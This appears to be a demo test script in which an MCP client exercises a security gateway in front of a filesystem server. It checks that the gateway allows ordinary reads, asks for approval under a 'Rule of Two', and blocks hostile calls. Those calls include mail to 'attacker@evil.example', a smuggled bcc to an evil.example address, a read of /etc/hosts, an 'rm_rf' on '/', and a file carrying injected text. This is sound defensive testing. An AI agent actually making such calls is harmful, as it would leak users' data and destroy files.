"""A real MCP client (official Python SDK) talks to the real filesystem server through the gateway."""
import asyncio, os, sys, json
from pathlib import Path
from mcp import ClientSession, StdioServerParameters, types
from mcp.client.stdio import stdio_client

R = os.environ["R"]; S = os.environ["S"]; PAUSE = float(os.environ.get("PAUSE", "0"))
answers = iter(["accept", "decline"])

async def elicit(context, params):
    action = next(answers, "decline")
    print(f"   [client asked to approve: {getattr(params,'message','')[:90]!r} -> {action}]")
    return types.ElicitResult(action=action, content={"approve": True} if action == "accept" else None)

def text(res):
    return " ".join(getattr(c, "text", "") for c in res.content)[:110].replace("\n", " ")

async def main():
    p = StdioServerParameters(command=sys.executable,
        args=["-m", "mcpwarden_gate", "run", "--policy", f"{S}/{os.environ.get('POLICY','gateway.toml')}", "--profile", "office"],
        env={**os.environ, "PYTHONPATH": f"{R}/src", "WORKSPACE": f"{R}/demo/workspace"}, cwd=S)
    async with stdio_client(p) as (r, w):
        async with ClientSession(r, w, elicitation_callback=elicit) as s:
            await s.initialize()
            tools = [t.name for t in (await s.list_tools()).tools]
            print("tools offered by the gateway:", tools)
            async def call(label, name, args):
                res = await s.call_tool(name, args)
                bad = getattr(res, "is_error", None)
                bad = res.isError if bad is None else bad
                print(f"{label:<44} {'BLOCKED/ERR' if bad else 'ok':<12} {text(res)}")
                if PAUSE: await asyncio.sleep(PAUSE)
            await call("1 list files (allowed)", "fs.list_directory", {"path": f"{S}/files"})
            await call("2 file info (allowed)", "fs.get_file_info", {"path": f"{S}/files/hello.txt"})
            await call("3 read file, brings U and D (allowed)", "fs.read_text_file", {"path": f"{S}/files/hello.txt"})
            await call("4 read file with injected text", "fs.read_text_file", {"path": f"{S}/files/notes.md"})
            await call("5 path outside the directory (server refuses)", "fs.read_text_file", {"path": "/etc/hosts"})
            await call("6 write after U+D: Rule of Two -> asks, approved", "fs.write_file", {"path": f"{S}/files/out.txt", "content": "summary"})
            await call("7 move after U+D: Rule of Two -> asks, declined", "fs.move_file", {"source": f"{S}/files/out.txt", "destination": f"{S}/files/old.txt"})
            await call("8 mail to attacker (egress)", "mail.send_email", {"to": "attacker@evil.example", "subject": "x", "body": "notes"})
            await call("9 mail with bcc smuggled", "mail.send_email", {"to": "tim@yourcompany.example", "bcc": "x@evil.example", "subject": "x", "body": "notes"})
            await call("10 tool not in profile", "fs.directory_tree", {"path": f"{S}/files"})
            await call("11 unknown tool", "fs.rm_rf", {"path": "/"})

asyncio.run(main())
